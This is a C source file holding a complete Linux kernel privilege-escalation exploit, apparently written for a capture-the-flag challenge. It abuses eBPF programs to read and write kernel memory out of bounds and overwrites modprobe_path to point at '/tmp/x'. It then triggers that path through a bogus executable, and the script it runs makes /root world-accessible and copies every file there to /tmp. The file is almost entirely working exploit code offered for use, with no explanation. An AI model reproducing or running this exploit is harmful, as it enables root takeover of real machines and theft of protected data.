#define _GNU_SOURCE
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <stdint.h>
#include <unistd.h>
#include <fcntl.h>
#include <sys/syscall.h>
#include <linux/bpf.h>

#define I(c,d,s,o,i) ((struct bpf_insn){.code=c,.dst_reg=d,.src_reg=s,.off=o,.imm=i})

int mfd;

int bpf_(int c, union bpf_attr *a, int s) { return syscall(__NR_bpf, c, a, s); }

int map_c() {
    union bpf_attr a = {.map_type = 2, .key_size = 4, .value_size = 0x100, .max_entries = 1};
    return bpf_(0, &a, sizeof(a));
}

int map_u(void *k, void *v) {
    union bpf_attr a = {.map_fd = mfd, .key = (uint64_t)k, .value = (uint64_t)v};
    return bpf_(2, &a, sizeof(a));
}

int map_l(void *k, void *v) {
    union bpf_attr a = {.map_fd = mfd, .key = (uint64_t)k, .value = (uint64_t)v};
    return bpf_(1, &a, sizeof(a));
}

int prog_l(struct bpf_insn *p, int n) {
    union bpf_attr a = {.prog_type = 1, .insns = (uint64_t)p, .insn_cnt = n, .license = (uint64_t)"GPL"};
    return bpf_(5, &a, sizeof(a));
}

int prog_r(int f) {
    char d[64] = {0};
    union bpf_attr a = {.test.prog_fd = f, .test.data_in = (uint64_t)d, .test.data_size_in = 64, .test.repeat = 1};
    return bpf_(10, &a, sizeof(a));
}

int oob_read_prog(int64_t off) {
    int n = 0;
    struct bpf_insn p[64];
    p[n++] = I(0x62, 10, 0, -4, 0);
    p[n++] = I(0x18, 1, 1, 0, mfd);
    p[n++] = I(0x00, 0, 0, 0, 0);
    p[n++] = I(0xbf, 2, 10, 0, 0);
    p[n++] = I(0x07, 2, 0, 0, -4);
    p[n++] = I(0x85, 0, 0, 0, 1);
    int j1 = n; p[n++] = I(0x15, 0, 0, 0, 0);
    p[n++] = I(0xbf, 6, 0, 0, 0);
    p[n++] = I(0x79, 7, 6, 0, 0);
    p[n++] = I(0x57, 7, 0, 0, 0x3F);
    p[n++] = I(0xb7, 8, 0, 0, 1);
    p[n++] = I(0x6f, 8, 7, 0, 0);
    p[n++] = I(0xb7, 9, 0, 0, 63);
    p[n++] = I(0xcf, 8, 9, 0, 0);
    p[n++] = I(0xb7, 1, 0, 0, (int32_t)(off & 0xFFFFFFFF));
    p[n++] = I(0xb7, 2, 0, 0, (int32_t)((off >> 32) & 0xFFFFFFFF));
    p[n++] = I(0x67, 2, 0, 0, 32);
    p[n++] = I(0x4f, 1, 2, 0, 0);
    p[n++] = I(0x5f, 8, 1, 0, 0);
    p[n++] = I(0x0f, 6, 8, 0, 0);
    p[n++] = I(0x79, 7, 6, 0, 0);
    p[n++] = I(0x18, 1, 1, 0, mfd);
    p[n++] = I(0x00, 0, 0, 0, 0);
    p[n++] = I(0xbf, 2, 10, 0, 0);
    p[n++] = I(0x07, 2, 0, 0, -4);
    p[n++] = I(0x85, 0, 0, 0, 1);
    int j2 = n; p[n++] = I(0x15, 0, 0, 0, 0);
    p[n++] = I(0x7b, 0, 7, 8, 0);
    int end = n;
    p[n++] = I(0xb7, 0, 0, 0, 0);
    p[n++] = I(0x95, 0, 0, 0, 0);
    p[j1].off = end - j1 - 1;
    p[j2].off = end - j2 - 1;
    return prog_l(p, n);
}

int oob_write_prog(int64_t off, uint64_t val) {
    int n = 0;
    struct bpf_insn p[64];
    p[n++] = I(0x62, 10, 0, -4, 0);
    p[n++] = I(0x18, 1, 1, 0, mfd);
    p[n++] = I(0x00, 0, 0, 0, 0);
    p[n++] = I(0xbf, 2, 10, 0, 0);
    p[n++] = I(0x07, 2, 0, 0, -4);
    p[n++] = I(0x85, 0, 0, 0, 1);
    int j1 = n; p[n++] = I(0x15, 0, 0, 0, 0);
    p[n++] = I(0xbf, 6, 0, 0, 0);
    p[n++] = I(0x79, 7, 6, 0, 0);
    p[n++] = I(0x57, 7, 0, 0, 0x3F);
    p[n++] = I(0xb7, 8, 0, 0, 1);
    p[n++] = I(0x6f, 8, 7, 0, 0);
    p[n++] = I(0xb7, 9, 0, 0, 63);
    p[n++] = I(0xcf, 8, 9, 0, 0);
    p[n++] = I(0xb7, 1, 0, 0, (int32_t)(off & 0xFFFFFFFF));
    p[n++] = I(0xb7, 2, 0, 0, (int32_t)((off >> 32) & 0xFFFFFFFF));
    p[n++] = I(0x67, 2, 0, 0, 32);
    p[n++] = I(0x4f, 1, 2, 0, 0);
    p[n++] = I(0x5f, 8, 1, 0, 0);
    p[n++] = I(0x0f, 6, 8, 0, 0);
    p[n++] = I(0xb7, 3, 0, 0, (int32_t)(val & 0xFFFFFFFF));
    p[n++] = I(0xb7, 4, 0, 0, (int32_t)((val >> 32) & 0xFFFFFFFF));
    p[n++] = I(0x67, 4, 0, 0, 32);
    p[n++] = I(0x4f, 3, 4, 0, 0);
    p[n++] = I(0x7b, 6, 3, 0, 0);
    int end = n;
    p[n++] = I(0xb7, 0, 0, 0, 0);
    p[n++] = I(0x95, 0, 0, 0, 0);
    p[j1].off = end - j1 - 1;
    return prog_l(p, n);
}

uint64_t arb_read(int64_t off) {
    uint32_t k = 0; uint64_t v[32] = {0}; v[0] = 63;
    map_u(&k, v);
    int fd = oob_read_prog(off);
    if (fd < 0) return 0;
    prog_r(fd); close(fd);
    map_l(&k, v);
    return v[1];
}

void arb_write(int64_t off, uint64_t val) {
    uint32_t k = 0; uint64_t v[32] = {0}; v[0] = 63;
    map_u(&k, v);
    int fd = oob_write_prog(off, val);
    if (fd < 0) return;
    prog_r(fd); close(fd);
}

int is_heap(uint64_t v) {
    if ((v >> 48) != 0xffff) return 0;
    if ((v >> 32) == 0xffffffff) return 0;
    uint64_t mid = (v >> 40) & 0xff;
    return (mid >= 0x88 && mid <= 0xc8);
}

int is_kern(uint64_t v) {
    if ((v >> 32) != 0xffffffff) return 0;
    uint64_t mid = (v >> 24) & 0xff;
    return (mid >= 0x80 && mid <= 0xc0);
}

int main() {
    setbuf(stdout, NULL);
    printf("=== PWN ===\n");

    mfd = map_c();
    if (mfd < 0) { perror("map"); return 1; }
    printf("[+] map: %d\n", mfd);

    system("echo '#!/bin/sh' > /tmp/x");
    system("echo 'chmod 777 /root' >> /tmp/x");
    system("echo 'cat /root/* > /tmp/f' >> /tmp/x");
    system("chmod +x /tmp/x");
    system("echo -ne '\\xff\\xff\\xff\\xff' > /tmp/pwn");
    system("chmod +x /tmp/pwn");

    printf("[*] Scan\n");

    uint64_t heap = 0;
    uint64_t kptr = 0;

    for (int64_t off = -0x800; off < 0x200; off += 8) {
        uint64_t v = arb_read(off);
        if (v == 0) continue;
        if (is_kern(v) && kptr == 0) {
            kptr = v;
            printf("[+] kptr @%ld: 0x%lx\n", off, v);
        }
        if (is_heap(v) && heap == 0) {
            heap = v;
            printf("[+] heap @%ld: 0x%lx\n", off, v);
        }
        if (heap && kptr) break;
    }

    if (!kptr) { printf("[-] No kptr\n"); return 1; }
    if (!heap) { printf("[!] No heap\n"); heap = 0xffff888000000000ULL + 0x1000000; }

    printf("[*] heap: 0x%lx\n", heap);
    printf("[*] kptr: 0x%lx\n", kptr);

    /* Extract physical offset using 1GB alignment (works for typical physmap) */
    uint64_t our_phys_1gb = heap & 0x3fffffffULL;
    printf("[*] our_phys_1gb: 0x%lx (%.1fMB)\n", our_phys_1gb, (double)our_phys_1gb / 0x100000);

    int found = 0;

    /*
     * Key insight: The heap pointer we leak is from bpf_map struct,
     * but our OOB operates relative to the map VALUE storage (different allocation).
     * We can't reliably calculate within-page offset.
     *
     * Strategy: Try multiple within-page offsets starting with 0x1e0.
     * modprobe_path within-page offset = 0x020be1e0 & 0xfff = 0x1e0.
     */

    /* Calculate expected offset to modprobe_path */
    /* modprobe_path at file offset 0x12be1e0 in vmlinux */
    /* Kernel physical base = 0x1000000, so mp_phys = 0x1000000 + 0x12be1e0 = 0x22be1e0 */
    int64_t mp_phys = 0x022be1e0;
    int64_t expected_off = (int64_t)mp_phys - (int64_t)our_phys_1gb;
    printf("[*] Expected offset: %ld (%.1fMB)\n", expected_off, (double)expected_off / 0x100000);

    /*
     * FOCUSED SEARCH:
     * Search around expected offset ±8MB, trying ALL 256-byte aligned within-page offsets.
     * This covers all possible slab allocator alignments.
     */

    int64_t search_start = expected_off - 0x800000;  /* -8MB from expected */
    int64_t search_end = expected_off + 0x800000;    /* +8MB from expected */
    if (search_start < -0x2000000) search_start = -0x2000000;  /* Don't go too negative */

    printf("[*] Focused search: %.1fMB to %.1fMB, all 256B offsets...\n",
           (double)search_start / 0x100000, (double)search_end / 0x100000);

    for (int64_t page = (search_start & ~0xfffL); page <= search_end && !found; page += 0x1000) {
        /* Try all 16 possible 256-byte aligned offsets in this page */
        for (int64_t inpage = 0; inpage < 0x1000 && !found; inpage += 0x100) {
            int64_t off = page + inpage;
            if (off < search_start || off > search_end) continue;

            uint64_t val = arb_read(off);
            char *c = (char*)&val;

            if (c[0] == '/' && c[1] >= 'a' && c[1] <= 'z') {
                if ((c[1] == 's' && c[2] == 'b') || (c[1] == 'u' && c[2] == 's')) {
                    printf("[+] FOUND @%ld (inpage=0x%lx): \"%.8s\"\n", off, inpage, c);
                    arb_write(off, 0x0000782f706d742fULL);
                    printf("[*] Trigger\n");
                    system("/tmp/pwn 2>/dev/null");
                    sleep(1);
                    printf("[*] Flag:\n");
                    system("cat /tmp/f 2>/dev/null");
                    system("cat /root/* 2>/dev/null");
                    found = 1;
                }
            }
        }
        if (!found && page % 0x400000 == 0)
            printf("[*] %.1fMB...\n", (double)page / 0x100000);
    }

    /* Wider search if focused search fails */
    if (!found) {
        printf("[*] Wider search: -32MB to +64MB (only 0x1e0 inpage)...\n");
        for (int64_t page = -0x2000000; page <= 0x4000000 && !found; page += 0x1000) {
            int64_t off = page + 0x1e0;
            uint64_t val = arb_read(off);
            char *c = (char*)&val;

            if (c[0] == '/' && c[1] >= 'a' && c[1] <= 'z') {
                if ((c[1] == 's' && c[2] == 'b') || (c[1] == 'u' && c[2] == 's')) {
                    printf("[+] FOUND @%ld: \"%.8s\"\n", off, c);
                    arb_write(off, 0x0000782f706d742fULL);
                    printf("[*] Trigger\n");
                    system("/tmp/pwn 2>/dev/null");
                    sleep(1);
                    printf("[*] Flag:\n");
                    system("cat /tmp/f 2>/dev/null");
                    system("cat /root/* 2>/dev/null");
                    found = 1;
                }
            }
            if (!found && page % 0x1000000 == 0)
                printf("[*] %ldMB...\n", page / 0x100000);
        }
    }

    /* Phase 2: Try other within-page offsets (256-byte aligned) */
    if (!found) {
        printf("[*] Phase 2: Trying other within-page offsets...\n");
        int64_t alt_offsets[] = {0x1e0, 0x0e0, 0x2e0, 0x3e0, 0x4e0, 0x5e0, 0x6e0, 0x7e0};
        int nalt = sizeof(alt_offsets) / sizeof(alt_offsets[0]);

        for (int ai = 0; ai < nalt && !found; ai++) {
            int64_t alt_inpage = alt_offsets[ai];
            /* Skip 0x1e0 as we already tried it in wider search */
            if (alt_inpage == 0x1e0) continue;

            printf("[*] Trying inpage=0x%lx (-32MB to +64MB)...\n", alt_inpage);

            /* Search negative direction */
            for (int64_t page = -0x1000; page >= -0x2000000 && !found; page -= 0x1000) {
                int64_t off = page + alt_inpage;
                uint64_t val = arb_read(off);
                char *c = (char*)&val;

                if (c[0] == '/' && c[1] >= 'a' && c[1] <= 'z') {
                    if ((c[1] == 's' && c[2] == 'b') || (c[1] == 'u' && c[2] == 's')) {
                        printf("[+] FOUND @%ld: \"%.8s\"\n", off, c);
                        arb_write(off, 0x0000782f706d742fULL);
                        printf("[*] Trigger\n");
                        system("/tmp/pwn 2>/dev/null");
                        sleep(1);
                        system("cat /tmp/f 2>/dev/null");
                        system("cat /root/* 2>/dev/null");
                        found = 1;
                    }
                }
            }

            /* Search positive direction */
            for (int64_t page = 0; page <= 0x4000000 && !found; page += 0x1000) {
                int64_t off = page + alt_inpage;
                uint64_t val = arb_read(off);
                char *c = (char*)&val;

                if (c[0] == '/' && c[1] >= 'a' && c[1] <= 'z') {
                    if ((c[1] == 's' && c[2] == 'b') || (c[1] == 'u' && c[2] == 's')) {
                        printf("[+] FOUND @%ld: \"%.8s\"\n", off, c);
                        arb_write(off, 0x0000782f706d742fULL);
                        printf("[*] Trigger\n");
                        system("/tmp/pwn 2>/dev/null");
                        sleep(1);
                        system("cat /tmp/f 2>/dev/null");
                        system("cat /root/* 2>/dev/null");
                        found = 1;
                    }
                }
            }
        }
    }

    printf("\n[*] Done\n");
    system("cat /tmp/f 2>/dev/null || echo 'Nope'");
    close(mfd);
    return 0;
}
